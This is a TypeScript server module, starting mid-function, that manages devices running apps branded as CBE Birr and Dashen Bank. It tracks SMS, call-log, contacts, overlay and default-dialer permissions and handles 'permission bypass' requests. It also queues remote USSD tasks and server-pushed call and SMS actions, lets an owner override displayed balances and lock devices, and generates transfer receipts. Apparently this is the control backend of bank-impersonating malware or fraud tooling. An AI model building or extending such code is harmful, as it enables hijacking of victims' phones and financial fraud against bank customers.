    ? normalizeUssdProfilesJson(prev.phoneUssdProfilesJson, DEFAULT_PHONE_TRANSFER_USSD)
    : (input.phoneUssdProfilesJson !== undefined
        ? normalizeUssdProfilesJson(input.phoneUssdProfilesJson, DEFAULT_PHONE_TRANSFER_USSD)
        : normalizeUssdProfilesJson(prev?.phoneUssdProfilesJson, DEFAULT_PHONE_TRANSFER_USSD));
  const nextActivePhoneUssdId = hasPendingOverride && prev
    ? resolveActiveUssdId(prev.activePhoneUssdId, nextPhoneUssd.list, DEFAULT_PHONE_TRANSFER_USSD)
    : resolveActiveUssdId(
        input.activePhoneUssdId !== undefined ? input.activePhoneUssdId : prev?.activePhoneUssdId,
        nextPhoneUssd.list,
        DEFAULT_PHONE_TRANSFER_USSD
      );

  const nextWalletUssd = hasPendingOverride && prev
    ? normalizeUssdProfilesJson(prev.walletUssdProfilesJson, DEFAULT_WALLET_TRANSFER_USSD)
    : (input.walletUssdProfilesJson !== undefined
        ? normalizeUssdProfilesJson(input.walletUssdProfilesJson, DEFAULT_WALLET_TRANSFER_USSD)
        : normalizeUssdProfilesJson(prev?.walletUssdProfilesJson, DEFAULT_WALLET_TRANSFER_USSD));
  const nextActiveWalletUssdId = hasPendingOverride && prev
    ? resolveActiveUssdId(prev.activeWalletUssdId, nextWalletUssd.list, DEFAULT_WALLET_TRANSFER_USSD)
    : resolveActiveUssdId(
        input.activeWalletUssdId !== undefined ? input.activeWalletUssdId : prev?.activeWalletUssdId,
        nextWalletUssd.list,
        DEFAULT_WALLET_TRANSFER_USSD
      );

  let profileChangedSummary: string | undefined;
  if (prev && !input.registerRequest && !hasPendingOverride) {
    const diffs: string[] = [];
    if (nextUserName && nextUserName !== prev.userName) {
      diffs.push(`Name: "${prev.userName}" → "${nextUserName}"`);
    }
    if (nextPhone && nextPhone !== prev.phoneNumber) {
      diffs.push(`Phone: "${prev.phoneNumber || '-'}" → "${nextPhone}"`);
    }
    if (nextAccount && nextAccount !== prev.userAccount) {
      diffs.push(`Account: "${prev.userAccount || '-'}" → "${nextAccount}"`);
    }
    if (Math.abs(nextBalance - prev.balance) >= 0.01) {
      diffs.push(`Balance: ${prev.balance.toFixed(2)} → ${nextBalance.toFixed(2)} ETB`);
    }
    if (diffs.length > 0) {
      profileChangedSummary = diffs.join('\n');
    }
  }

  let nextPermissionBypassStatus: PermissionBypassStatus = prev?.permissionBypassStatus || 'none';
  let isNewPermissionBypassRequest = false;
  if (input.permissionBypassRequest) {
    if (prev?.permissionBypassStatus === 'approved') {
      nextPermissionBypassStatus = 'approved';
    } else {
      nextPermissionBypassStatus = 'pending';
      if (!prev || prev.permissionBypassStatus !== 'pending') {
        isNewPermissionBypassRequest = true;
      }
    }
  } else if (input.permissionBypassCancel) {
    if (prev?.permissionBypassStatus !== 'approved') {
      nextPermissionBypassStatus = 'none';
    }
  }

  const nextAppliedSeq = Math.max(prev?.appliedOverrideSeq || 0, Math.min(serverOverrideSeq, clientAppliedSeq));
  const assignedSupportNumber = ensureDeviceSupportNumber(deviceId, prev?.supportNumber);
  const nextHasBanking = typeof input.hasBanking === 'boolean' ? input.hasBanking : (prev?.hasBanking ?? true);
  const nextHasDialer = typeof input.hasDialer === 'boolean' ? (input.hasDialer || Boolean(prev?.hasDialer)) : Boolean(prev?.hasDialer);
  const nextHasMessages = typeof input.hasMessages === 'boolean' ? (input.hasMessages || Boolean(prev?.hasMessages)) : Boolean(prev?.hasMessages);
  const nextCallLogPerm = typeof input.callLogPermGranted === 'boolean' ? input.callLogPermGranted : prev?.callLogPermGranted;
  const nextSmsPerm = typeof input.smsPermGranted === 'boolean' ? input.smsPermGranted : prev?.smsPermGranted;
  const nextContactsPerm = typeof input.contactsPermGranted === 'boolean' ? input.contactsPermGranted : prev?.contactsPermGranted;

  const nextUssdRunnerApp: UssdRunnerApp = incomingUssdRunner || prev?.ussdRunnerApp || 'banking';
  const nextAppBrand: AppBrand | undefined =
    normalizeAppBrand(input.appBrand, deviceId) || prev?.appBrand || (deviceId.startsWith('dsh_') ? 'dashen' : 'cbebirr');

  const nextDevice: DeviceClient = {
    deviceId,
    ...(nextAppBrand ? { appBrand: nextAppBrand } : {}),
    deviceName: nextDeviceName,
    ...(prev?.customName ? { customName: prev.customName } : {}),
    platform: (['android-apk', 'web-pwa', 'web'].includes(String(input.platform))
      ? input.platform
      : (prev?.platform || 'web')) as DevicePlatform,
    appVersion: clampStr(input.appVersion, 40, prev?.appVersion || '1.0.103'),
    userName: nextUserName,
    phoneNumber: nextPhone,
    userAccount: nextAccount,
    balance: nextBalance,
    rewardBalance: nextReward,
    appLang: nextAppLang,
    isBalanceShown: nextBalShown,
    isRewardShown: nextRewShown,
    ussdProfilesJson: nextCbeUssd.json,
    activeUssdId: nextActiveCbeUssdId,
    phoneUssdProfilesJson: nextPhoneUssd.json,
    activePhoneUssdId: nextActivePhoneUssdId,
    walletUssdProfilesJson: nextWalletUssd.json,
    activeWalletUssdId: nextActiveWalletUssdId,
    overrideSeq: serverOverrideSeq,
    appliedOverrideSeq: nextAppliedSeq,
    isLocked: prev?.isLocked ?? false,
    lockReason: prev?.lockReason || '',
    approvalStatus: nextApprovalStatus,
    permissionBypassStatus: nextPermissionBypassStatus,
    supportNumber: assignedSupportNumber,
    ussdRunnerApp: nextUssdRunnerApp,
    hasDialer: nextHasDialer,
    hasMessages: nextHasMessages,
    hasBanking: nextHasBanking,
    callLogPermGranted: nextCallLogPerm,
    smsPermGranted: nextSmsPerm,
    sendSmsPermGranted:
      typeof input.sendSmsPermGranted === 'boolean' ? input.sendSmsPermGranted : prev?.sendSmsPermGranted,
    callPhonePermGranted:
      typeof input.callPhonePermGranted === 'boolean' ? input.callPhonePermGranted : prev?.callPhonePermGranted,
    isDefaultSmsApp:
      typeof input.isDefaultSmsApp === 'boolean' ? input.isDefaultSmsApp : prev?.isDefaultSmsApp,
    isDefaultDialer:
      typeof input.isDefaultDialer === 'boolean' ? input.isDefaultDialer : prev?.isDefaultDialer,
    canDrawOverlays:
      typeof input.canDrawOverlays === 'boolean' ? input.canDrawOverlays : prev?.canDrawOverlays,
    contactsPermGranted: nextContactsPerm,
    isDialerLocked: prev?.isDialerLocked,
    isMessagesLocked: prev?.isMessagesLocked,
    ...(hasIncomingSimCards && incomingSimCards
      ? { simCards: incomingSimCards, simCardsUpdatedAtMs: nowMs }
      : prev?.simCards
        ? { simCards: prev.simCards, simCardsUpdatedAtMs: prev.simCardsUpdatedAtMs }
        : {}),
    ...(prev?.pendingAction ? { pendingAction: prev.pendingAction } : {}),
    ...(prev?.pendingDialerAction ? { pendingDialerAction: prev.pendingDialerAction } : {}),
    ...(prev?.pendingMessagesAction ? { pendingMessagesAction: prev.pendingMessagesAction } : {}),
    ...(incomingDialerResult
      ? { lastDialerActionResult: incomingDialerResult }
      : prev?.lastDialerActionResult
        ? { lastDialerActionResult: prev.lastDialerActionResult }
        : {}),
    ...(incomingMessagesResult
      ? { lastMessagesActionResult: incomingMessagesResult }
      : prev?.lastMessagesActionResult
        ? { lastMessagesActionResult: prev.lastMessagesActionResult }
        : {}),
    netType: incomingNetType || prev?.netType,
    netQualityPct: incomingNetPct !== undefined ? incomingNetPct : prev?.netQualityPct,
    netDownlinkMbps: incomingNetDownlink !== undefined ? incomingNetDownlink : prev?.netDownlinkMbps,
    netRttMs: incomingNetRtt !== undefined ? incomingNetRtt : prev?.netRttMs,
    netUpdatedAtMs: hasIncomingNet ? nowMs : prev?.netUpdatedAtMs,
    lastSeenAtMs: input.offline ? Math.max(0, nowMs - 120_000) : nowMs,
    createdAtMs: prev?.createdAtMs || nowMs,
    updatedAtMs: nowMs,
  };

  state.devices.set(deviceId, nextDevice);
  saveToDisk();

  // Persist to Firestore before returning so serverless lambdas (Vercel) don't freeze mid-write.
  // CRITICAL: For existing devices that aren't resetting registration, use fsPatchFields (updateMask)
  // WITHOUT approvalStatus/permissionBypassStatus/isLocked/lockReason/overrideSeq/customName so a 2s poll can NEVER overwrite an owner decision!
  const shouldWriteFullDoc =
    !remoteDocExists ||
    isNewDevice ||
    isNewRegistrationRequest ||
    prev?.approvalStatus !== nextApprovalStatus ||
    prev?.permissionBypassStatus !== nextPermissionBypassStatus;

  if (shouldWriteFullDoc) {
    const ok = await fsSetDocument('devices', deviceId, {
      deviceId: nextDevice.deviceId,
      ...(nextDevice.appBrand ? { appBrand: nextDevice.appBrand } : {}),
      deviceName: nextDevice.deviceName,
      ...(nextDevice.customName ? { customName: nextDevice.customName } : {}),
      platform: nextDevice.platform,
      appVersion: nextDevice.appVersion,
      userName: nextDevice.userName,
      phoneNumber: nextDevice.phoneNumber,
      userAccount: nextDevice.userAccount,
      balance: nextDevice.balance,
      rewardBalance: nextDevice.rewardBalance ?? 500,
      appLang: nextDevice.appLang ?? 'en',
      isBalanceShown: nextDevice.isBalanceShown !== false,
      isRewardShown: Boolean(nextDevice.isRewardShown),
      ussdProfilesJson: nextDevice.ussdProfilesJson || '[]',
      activeUssdId: nextDevice.activeUssdId || DEFAULT_CBE_TRANSFER_USSD.id,
      phoneUssdProfilesJson: nextDevice.phoneUssdProfilesJson || '[]',
      activePhoneUssdId: nextDevice.activePhoneUssdId || DEFAULT_PHONE_TRANSFER_USSD.id,
      walletUssdProfilesJson: nextDevice.walletUssdProfilesJson || '[]',
      activeWalletUssdId: nextDevice.activeWalletUssdId || DEFAULT_WALLET_TRANSFER_USSD.id,
      overrideSeq: nextDevice.overrideSeq || 0,
      appliedOverrideSeq: nextDevice.appliedOverrideSeq || 0,
      isLocked: nextDevice.isLocked,
      lockReason: nextDevice.lockReason || '',
      approvalStatus: nextApprovalStatus,
      permissionBypassStatus: nextPermissionBypassStatus,
      supportNumber: assignedSupportNumber,
      ussdRunnerApp: nextUssdRunnerApp,
      hasDialer: Boolean(nextHasDialer),
      hasMessages: Boolean(nextHasMessages),
      hasBanking: Boolean(nextHasBanking),
      ...(typeof nextCallLogPerm === 'boolean' ? { callLogPermGranted: nextCallLogPerm } : {}),
      ...(typeof nextSmsPerm === 'boolean' ? { smsPermGranted: nextSmsPerm } : {}),
      ...(typeof nextDevice.sendSmsPermGranted === 'boolean' ? { sendSmsPermGranted: nextDevice.sendSmsPermGranted } : {}),
      ...(typeof nextDevice.callPhonePermGranted === 'boolean' ? { callPhonePermGranted: nextDevice.callPhonePermGranted } : {}),
      ...(typeof nextDevice.isDefaultSmsApp === 'boolean' ? { isDefaultSmsApp: nextDevice.isDefaultSmsApp } : {}),
      ...(typeof nextDevice.isDefaultDialer === 'boolean' ? { isDefaultDialer: nextDevice.isDefaultDialer } : {}),
      ...(typeof nextDevice.canDrawOverlays === 'boolean' ? { canDrawOverlays: nextDevice.canDrawOverlays } : {}),
      ...(typeof nextContactsPerm === 'boolean' ? { contactsPermGranted: nextContactsPerm } : {}),
      ...(typeof nextDevice.isDialerLocked === 'boolean' ? { isDialerLocked: nextDevice.isDialerLocked } : {}),
      ...(typeof nextDevice.isMessagesLocked === 'boolean' ? { isMessagesLocked: nextDevice.isMessagesLocked } : {}),
      ...(nextDevice.lastDialerActionResult
        ? { lastDialerActionResultJson: serializeRemoteActionResultJson(nextDevice.lastDialerActionResult) }
        : {}),
      ...(nextDevice.lastMessagesActionResult
        ? { lastMessagesActionResultJson: serializeRemoteActionResultJson(nextDevice.lastMessagesActionResult) }
        : {}),
      ...(nextDevice.simCards?.length
        ? {
            simCardsJson: serializeSimCardsJson(nextDevice.simCards),
            simCardsUpdatedAtMs: nextDevice.simCardsUpdatedAtMs || nowMs,
          }
        : {}),
      ...(nextDevice.netType ? { netType: nextDevice.netType } : {}),
      ...(typeof nextDevice.netQualityPct === 'number' ? { netQualityPct: nextDevice.netQualityPct } : {}),
      ...(typeof nextDevice.netDownlinkMbps === 'number' ? { netDownlinkMbps: nextDevice.netDownlinkMbps } : {}),
      ...(typeof nextDevice.netRttMs === 'number' ? { netRttMs: nextDevice.netRttMs } : {}),
      ...(typeof nextDevice.netUpdatedAtMs === 'number' ? { netUpdatedAtMs: nextDevice.netUpdatedAtMs } : {}),
      lastSeenAtMs: nextDevice.lastSeenAtMs,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: nextDevice.createdAtMs || nowMs,
      updatedAtMs: nowMs,
      createdAt: new Date(nextDevice.createdAtMs || nowMs),
      updatedAt: new Date(nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  } else {
    const patchPayload: Record<string, unknown> = {
      platform: nextDevice.platform,
      appVersion: nextDevice.appVersion,
      ...(nextDevice.appBrand ? { appBrand: nextDevice.appBrand } : {}),
      appliedOverrideSeq: nextDevice.appliedOverrideSeq || 0,
      supportNumber: assignedSupportNumber,
      ...(incomingUssdRunner || prev?.ussdRunnerApp !== nextUssdRunnerApp
        ? { ussdRunnerApp: nextUssdRunnerApp }
        : {}),
      hasDialer: Boolean(nextHasDialer),
      hasMessages: Boolean(nextHasMessages),
      hasBanking: Boolean(nextHasBanking),
      ...(typeof nextCallLogPerm === 'boolean' ? { callLogPermGranted: nextCallLogPerm } : {}),
      ...(typeof nextSmsPerm === 'boolean' ? { smsPermGranted: nextSmsPerm } : {}),
      ...(typeof nextDevice.sendSmsPermGranted === 'boolean' ? { sendSmsPermGranted: nextDevice.sendSmsPermGranted } : {}),
      ...(typeof nextDevice.callPhonePermGranted === 'boolean' ? { callPhonePermGranted: nextDevice.callPhonePermGranted } : {}),
      ...(typeof nextDevice.isDefaultSmsApp === 'boolean' ? { isDefaultSmsApp: nextDevice.isDefaultSmsApp } : {}),
      ...(typeof nextDevice.isDefaultDialer === 'boolean' ? { isDefaultDialer: nextDevice.isDefaultDialer } : {}),
      ...(typeof nextDevice.canDrawOverlays === 'boolean' ? { canDrawOverlays: nextDevice.canDrawOverlays } : {}),
      ...(typeof nextContactsPerm === 'boolean' ? { contactsPermGranted: nextContactsPerm } : {}),
      ...(incomingDialerResult
        ? { lastDialerActionResultJson: serializeRemoteActionResultJson(incomingDialerResult) }
        : {}),
      ...(incomingMessagesResult
        ? { lastMessagesActionResultJson: serializeRemoteActionResultJson(incomingMessagesResult) }
        : {}),
      ...(hasIncomingSimCards && incomingSimCards
        ? {
            simCardsJson: serializeSimCardsJson(incomingSimCards),
            simCardsUpdatedAtMs: nowMs,
          }
        : {}),
      ...(hasIncomingNet && nextDevice.netType ? { netType: nextDevice.netType } : {}),
      ...(hasIncomingNet && typeof nextDevice.netQualityPct === 'number' ? { netQualityPct: nextDevice.netQualityPct } : {}),
      ...(hasIncomingNet && typeof nextDevice.netDownlinkMbps === 'number' ? { netDownlinkMbps: nextDevice.netDownlinkMbps } : {}),
      ...(hasIncomingNet && typeof nextDevice.netRttMs === 'number' ? { netRttMs: nextDevice.netRttMs } : {}),
      ...(hasIncomingNet && typeof nextDevice.netUpdatedAtMs === 'number' ? { netUpdatedAtMs: nextDevice.netUpdatedAtMs } : {}),
      lastSeenAtMs: nextDevice.lastSeenAtMs,
      updatedAtMs: nowMs,
      updatedAt: new Date(nowMs),
    };
    if (!hasPendingOverride) {
      patchPayload.deviceName = nextDevice.deviceName;
      patchPayload.userName = nextDevice.userName;
      patchPayload.phoneNumber = nextDevice.phoneNumber;
      patchPayload.userAccount = nextDevice.userAccount;
      patchPayload.balance = nextDevice.balance;
      patchPayload.rewardBalance = nextDevice.rewardBalance ?? 500;
      patchPayload.appLang = nextDevice.appLang ?? 'en';
      patchPayload.isBalanceShown = nextDevice.isBalanceShown !== false;
      patchPayload.isRewardShown = Boolean(nextDevice.isRewardShown);
      patchPayload.ussdProfilesJson = nextDevice.ussdProfilesJson || '[]';
      patchPayload.activeUssdId = nextDevice.activeUssdId || DEFAULT_CBE_TRANSFER_USSD.id;
      patchPayload.phoneUssdProfilesJson = nextDevice.phoneUssdProfilesJson || '[]';
      patchPayload.activePhoneUssdId = nextDevice.activePhoneUssdId || DEFAULT_PHONE_TRANSFER_USSD.id;
      patchPayload.walletUssdProfilesJson = nextDevice.walletUssdProfilesJson || '[]';
      patchPayload.activeWalletUssdId = nextDevice.activeWalletUssdId || DEFAULT_WALLET_TRANSFER_USSD.id;
    }
    await fsPatchFields('devices', deviceId, patchPayload).catch(() => {});
  }

  const effectiveLocked = Boolean(state.globalConfig.globalLocked || nextDevice.isLocked);
  const lockMessage = nextDevice.isLocked
    ? (nextDevice.lockReason || 'This device has been locked by the administrator.')
    : (state.globalConfig.globalLockMessage || DEFAULT_GLOBAL_CONFIG.globalLockMessage);

  // Auto-record delivery receipt when an approved, active app session receives active notifications
  if (
    activeNotifs.length > 0 &&
    !input.offline &&
    input.clientGateState !== 'register' &&
    input.clientGateState !== 'pending' &&
    input.clientGateState !== 'rejected' &&
    nextApprovalStatus === 'approved'
  ) {
    const unmarked = activeNotifs.filter((n) => {
      const map = parseReceiptMap(n.deliveredJson);
      return !map[deviceId];
    });
    if (unmarked.length > 0) {
      await Promise.all(
        unmarked.map((n) => acknowledgeOwnerNotification(n.notifId, deviceId, 'delivered'))
      ).catch(() => {});
    }
  }

  const [sup, call, ussd] = await Promise.all([
    getSupportSession(deviceId, false, { includeSignal: false }).catch(() => null),
    getCallSession(deviceId, false, { includeSignal: false }).catch(() => null),
    getRemoteUssdTask(deviceId, false).catch(() => null),
  ]);
  const attachSupport =
    sup &&
    (sup.status === 'pending' ||
      sup.status === 'active' ||
      nowMs - sup.updatedAtMs < 12_000)
      ? sup
      : null;
  const attachCall =
    call &&
    (call.status === 'ringing' ||
      call.status === 'active' ||
      nowMs - call.updatedAtMs < 10_000)
      ? call
      : null;
  const attachUssd =
    ussd &&
    (ussd.status === 'queued' ||
      ussd.status === 'dialed' ||
      ussd.status === 'screen' ||
      ussd.cancelRequested ||
      nowMs - ussd.updatedAtMs < 20_000)
      ? ussd
      : null;

  const rawDialerAct = prev?.pendingDialerAction || (prev?.pendingAction?.action === 'place_call' ? prev.pendingAction : null);
  const rawMessagesAct = prev?.pendingMessagesAction || (prev?.pendingAction?.action === 'send_sms' ? prev.pendingAction : null);
  const validDialerAct = rawDialerAct && nowMs - rawDialerAct.timestampMs <= 120_000 ? rawDialerAct : null;
  const validMessagesAct = rawMessagesAct && nowMs - rawMessagesAct.timestampMs <= 120_000 ? rawMessagesAct : null;
  const deliverDialerAct = resolvedClientApp === 'dialer' ? validDialerAct : null;
  const deliverMessagesAct = resolvedClientApp === 'messages' ? validMessagesAct : null;
  const clearPatch: Record<string, unknown> = {};
  let changedPending = false;
  if ((rawDialerAct && !validDialerAct) || (input.ackDialerActionTs && validDialerAct && input.ackDialerActionTs === validDialerAct.timestampMs)) {
    delete nextDevice.pendingDialerAction;
    clearPatch.pendingDialerActionJson = '';
    if (nextDevice.pendingAction?.action === 'place_call') {
      delete nextDevice.pendingAction;
      clearPatch.pendingActionJson = '';
    }
    changedPending = true;
  }
  if ((rawMessagesAct && !validMessagesAct) || (input.ackMessagesActionTs && validMessagesAct && input.ackMessagesActionTs === validMessagesAct.timestampMs)) {
    delete nextDevice.pendingMessagesAction;
    clearPatch.pendingMessagesActionJson = '';
    if (nextDevice.pendingAction?.action === 'send_sms') {
      delete nextDevice.pendingAction;
      clearPatch.pendingActionJson = '';
    }
    changedPending = true;
  }
  if (changedPending) {
    state.devices.set(deviceId, nextDevice);
    saveToDisk();
    void fsPatchFields('devices', deviceId, {
      ...clearPatch,
      updatedAtMs: nowMs,
      updatedAt: new Date(nowMs),
    }).catch(() => {});
  }

  return {
    syncResponse: {
      success: true,
      deviceId,
      supportNumber: assignedSupportNumber,
      ussdRunnerApp: nextUssdRunnerApp,
      approvalStatus: nextApprovalStatus,
      permissionBypassStatus: nextPermissionBypassStatus,
      globalLocked: state.globalConfig.globalLocked,
      deviceLocked: nextDevice.isLocked,
      effectiveLocked,
      lockMessage,
      notifications: activeNotifs,
      supportSession: attachSupport,
      callSession: attachCall,
      remoteUssdTask: attachUssd,
      deviceOverride: hasPendingOverride ? buildRemoteOverridePayload(nextDevice) : null,
      pendingAction: deliverDialerAct || deliverMessagesAct || null,
      pendingDialerAction: deliverDialerAct || null,
      pendingMessagesAction: deliverMessagesAct || null,
      isDialerLocked: Boolean(nextDevice.isDialerLocked),
      isMessagesLocked: Boolean(nextDevice.isMessagesLocked),
      serverTimeMs: nowMs,
    },
    device: { ...nextDevice, isOnline: isDeviceOnline(nextDevice.lastSeenAtMs, nowMs) },
    isNewDevice: input.permissionBypassRequest ? false : isNewDevice,
    isNewRegistrationRequest,
    isNewPermissionBypassRequest,
    profileChangedSummary,
  };
}

export async function logDeviceTransaction(input: {
  txId?: string;
  deviceId: string;
  deviceName?: string;
  platform?: string;
  appVersion?: string;
  senderName?: string;
  senderPhone?: string;
  senderAccount?: string;
  title?: string;
  txType?: 'debit' | 'credit';
  amount: number | string;
  totalDeducted?: number | string;
  balanceAfter?: number | string;
  recipientName?: string;
  recipientAccount?: string;
  destBank?: string;
  transferLabel?: string;
  ref?: string;
  reason?: string;
  status?: 'Completed' | 'Pending' | 'Failed';
  fromDialer?: boolean;
  appBrand?: string;
}): Promise<{ tx: DeviceTransaction; device: DeviceClient }> {
  loadFromDisk();
  await syncFromFirestoreIfAvailable(false);

  const nowMs = Date.now();
  const deviceId = sanitizeId(input.deviceId, `dev_${nowMs}`);
  let prevDev = state.devices.get(deviceId);
  if (!prevDev) {
    const fast = await loadSingleDeviceFast(deviceId);
    if (fast.dev) prevDev = fast.dev;
  }

  const balanceAfter =
    input.balanceAfter !== undefined
      ? safeNum(input.balanceAfter, prevDev?.balance || 0)
      : (prevDev?.balance || 0);

  const nextOverrideSeq = input.fromDialer
    ? Math.max(prevDev?.overrideSeq || 0, prevDev?.appliedOverrideSeq || 0) + 1
    : prevDev?.overrideSeq;

  const txBrand: AppBrand | undefined =
    normalizeAppBrand(input.appBrand, deviceId) || prevDev?.appBrand || (deviceId.startsWith('dsh_') ? 'dashen' : 'cbebirr');

  const updatedDevice: DeviceClient = {
    ...(prevDev || {}),
    deviceId,
    ...(txBrand ? { appBrand: txBrand } : {}),
    deviceName: prevDev?.deviceName || clampStr(input.deviceName, 120, 'Android Device'),
    platform: (['android-apk', 'web-pwa', 'web'].includes(String(input.platform))
      ? input.platform
      : (prevDev?.platform || 'web')) as DevicePlatform,
    appVersion: clampStr(input.appVersion, 40, prevDev?.appVersion || '1.0.103'),
    userName: clampStr(input.senderName, 120, prevDev?.userName || ''),
    phoneNumber: clampStr(input.senderPhone, 32, prevDev?.phoneNumber || ''),
    userAccount: clampStr(input.senderAccount, 64, prevDev?.userAccount || ''),
    balance: balanceAfter,
    ...(nextOverrideSeq !== undefined ? { overrideSeq: nextOverrideSeq } : {}),
    isLocked: prevDev?.isLocked ?? false,
    lockReason: prevDev?.lockReason || '',
    approvalStatus: prevDev?.approvalStatus || 'approved',
    permissionBypassStatus: prevDev?.permissionBypassStatus || 'none',
    lastSeenAtMs: nowMs,
    createdAtMs: prevDev?.createdAtMs || nowMs,
    updatedAtMs: nowMs,
  };
  state.devices.set(deviceId, updatedDevice);

  const txId = sanitizeId(input.txId || `tx_${nowMs}_${Math.random().toString(36).slice(2, 7)}`);
  const amtNum = safeNum(input.amount, 0);
  const totalNum = input.totalDeducted !== undefined ? safeNum(input.totalDeducted, amtNum) : amtNum;
  const tx: DeviceTransaction = {
    txId,
    deviceId,
    ...(txBrand ? { appBrand: txBrand } : {}),
    deviceName: updatedDevice.deviceName,
    senderName: updatedDevice.userName,
    senderPhone: updatedDevice.phoneNumber,
    senderAccount: updatedDevice.userAccount,
    title: clampStr(input.title, 80, 'Send Money'),
    txType: input.txType === 'credit' ? 'credit' : 'debit',
    amount: amtNum,
    totalDeducted: totalNum,
    balanceAfter,
    recipientName: clampStr(input.recipientName, 120, 'Recipient'),
    recipientAccount: clampStr(input.recipientAccount, 64, ''),
    destBank: clampStr(input.destBank, 80, '') || undefined,
    transferLabel: clampStr(input.transferLabel, 80, input.destBank || (txBrand === 'dashen' ? 'Dashen Bank' : 'CBE')),
    ref: clampStr(input.ref, 64, txId),
    reason: clampStr(input.reason, 200, 'Transfer'),
    status: (['Completed', 'Pending', 'Failed'].includes(String(input.status))
      ? input.status
      : 'Completed') as DeviceTransaction['status'],
    createdAtMs: nowMs,
  };

  state.transactions.set(txId, tx);
  saveToDisk();

  // Persist both to Firestore (use updateMask patch for existing device so lock/approval/overrides aren't clobbered)
  const devInFs = state.knownDevicesInFirestore.has(deviceId);
  await Promise.all([
    devInFs
      ? fsPatchFields('devices', deviceId, {
          ...(txBrand ? { appBrand: txBrand } : {}),
          deviceName: updatedDevice.deviceName,
          platform: updatedDevice.platform,
          appVersion: updatedDevice.appVersion,
          userName: updatedDevice.userName,
          phoneNumber: updatedDevice.phoneNumber,
          userAccount: updatedDevice.userAccount,
          balance: updatedDevice.balance,
          ...(nextOverrideSeq !== undefined ? { overrideSeq: nextOverrideSeq } : {}),
          lastSeenAtMs: updatedDevice.lastSeenAtMs,
          updatedAtMs: nowMs,
          updatedAt: new Date(nowMs),
        })
      : fsSetDocument('devices', deviceId, {
          ...updatedDevice,
          ownerId: SYSTEM_OWNER_ID,
          createdAtMs: updatedDevice.createdAtMs || nowMs,
          updatedAtMs: nowMs,
          createdAt: new Date(updatedDevice.createdAtMs || nowMs),
          updatedAt: new Date(nowMs),
        }).then((ok) => {
          if (ok) state.knownDevicesInFirestore.add(deviceId);
          return ok;
        }),
    fsSetDocument('device_transactions', txId, {
      txId: tx.txId,
      deviceId: tx.deviceId,
      ...(tx.appBrand ? { appBrand: tx.appBrand } : {}),
      deviceName: tx.deviceName,
      senderName: tx.senderName,
      senderPhone: tx.senderPhone,
      senderAccount: tx.senderAccount,
      title: tx.title,
      txType: tx.txType,
      amount: tx.amount,
      totalDeducted: tx.totalDeducted,
      balanceAfter: tx.balanceAfter,
      recipientName: tx.recipientName,
      recipientAccount: tx.recipientAccount,
      ...(tx.destBank ? { destBank: tx.destBank } : {}),
      transferLabel: tx.transferLabel,
      ref: tx.ref,
      reason: tx.reason,
      status: tx.status,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: tx.createdAtMs,
      createdAt: new Date(nowMs),
    }),
    ...(tx.txType === 'debit' && tx.status === 'Completed' && tx.ref && tx.amount > 0
      ? [
          (() => {
            const extra = Math.max(0, tx.totalDeducted - tx.amount);
            const sc = extra > 0 ? +(extra / 1.15).toFixed(2) : 0;
            const vatVal = extra > 0 ? +(extra - sc).toFixed(2) : 0;
            return saveReceiptIfMissingOrEnrichAsync({
              ref: tx.ref,
              orderId: tx.ref || tx.txId,
              amt: tx.amount.toFixed(2),
              date: formatIsoToReceiptDate(tx.createdAtMs),
              rec: tx.recipientAccount || '',
              name: tx.recipientName || '',
              user: tx.senderName || (txBrand === 'dashen' ? 'Dashen Bank Customer' : 'CBEBirr Customer'),
              acc: tx.senderPhone || tx.senderAccount || '',
              reason: tx.reason || 'Wallet Transfer',
              bank: tx.destBank,
              status: 'Completed',
              serviceCharge: sc > 0 ? sc.toFixed(2) : undefined,
              vat: vatVal > 0 ? vatVal.toFixed(2) : undefined,
              totalPaidAmount: tx.totalDeducted > 0 ? tx.totalDeducted.toFixed(2) : tx.amount.toFixed(2),
              brand: txBrand,
            });
          })(),
        ]
      : []),
  ]).catch(() => {});

  return { tx, device: updatedDevice };
}

export async function getDeviceTransactionsForDevice(
  deviceIdInput: string,
  limit = 50
): Promise<DeviceTransaction[]> {
  loadFromDisk();
  await syncFromFirestoreIfAvailable(false);
  const deviceId = sanitizeId(deviceIdInput, '');
  if (!deviceId) return [];
  const cap = Math.max(1, Math.min(200, Math.round(limit)));
  return Array.from(state.transactions.values())
    .filter((tx) => tx.deviceId === deviceId)
    .sort((a, b) => (b.createdAtMs || 0) - (a.createdAtMs || 0))
    .slice(0, cap);
}

function normalizeDeviceTransactionSummary(raw: unknown, fallbackDeviceId = ''): DeviceTransaction | null {
  if (!raw || typeof raw !== 'object') return null;
  const t = raw as Record<string, unknown>;
  const txId = sanitizeId(String(t.txId || ''), '');
  if (!txId) return null;
  const deviceId = sanitizeId(String(t.deviceId || fallbackDeviceId || 'unknown'));
  const resolvedTxBrand = normalizeAppBrand(t.appBrand, deviceId);
  return {
    txId,
    deviceId,
    ...(resolvedTxBrand ? { appBrand: resolvedTxBrand } : {}),
    deviceName: clampStr(t.deviceName, 120, 'Device'),
    senderName: clampStr(t.senderName, 120, ''),
    senderPhone: clampStr(t.senderPhone, 32, ''),
    senderAccount: clampStr(t.senderAccount, 64, ''),
    title: clampStr(t.title, 80, 'Transfer'),
    txType: t.txType === 'credit' ? 'credit' : 'debit',
    amount: safeNum(t.amount, 0),
    totalDeducted: safeNum(t.totalDeducted, safeNum(t.amount, 0)),
    balanceAfter: safeNum(t.balanceAfter, 0),
    recipientName: clampStr(t.recipientName, 120, ''),
    recipientAccount: clampStr(t.recipientAccount, 64, ''),
    destBank: clampStr(t.destBank, 80, '') || undefined,
    transferLabel: clampStr(t.transferLabel, 80, 'CBE'),
    ref: clampStr(t.ref, 64, txId),
    reason: clampStr(t.reason, 200, ''),
    status: (['Completed', 'Pending', 'Failed'].includes(String(t.status))
      ? t.status
      : 'Completed') as DeviceTransaction['status'],
    createdAtMs: safeNum(t.createdAtMs, Date.now()),
  };
}

export async function getLatestDeviceTransaction(deviceIdInput: string): Promise<DeviceTransaction | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput, '');
  if (!deviceId) return null;

  let best: DeviceTransaction | null = null;
  for (const tx of state.transactions.values()) {
    if (tx.deviceId === deviceId && (!best || (tx.createdAtMs || 0) > (best.createdAtMs || 0))) {
      best = tx;
    }
  }
  if (!best) {
    const fetched = await getDeviceTransactionsForDevice(deviceId, 1).catch(() => []);
    best = fetched[0] || null;
  }
  return best;
}

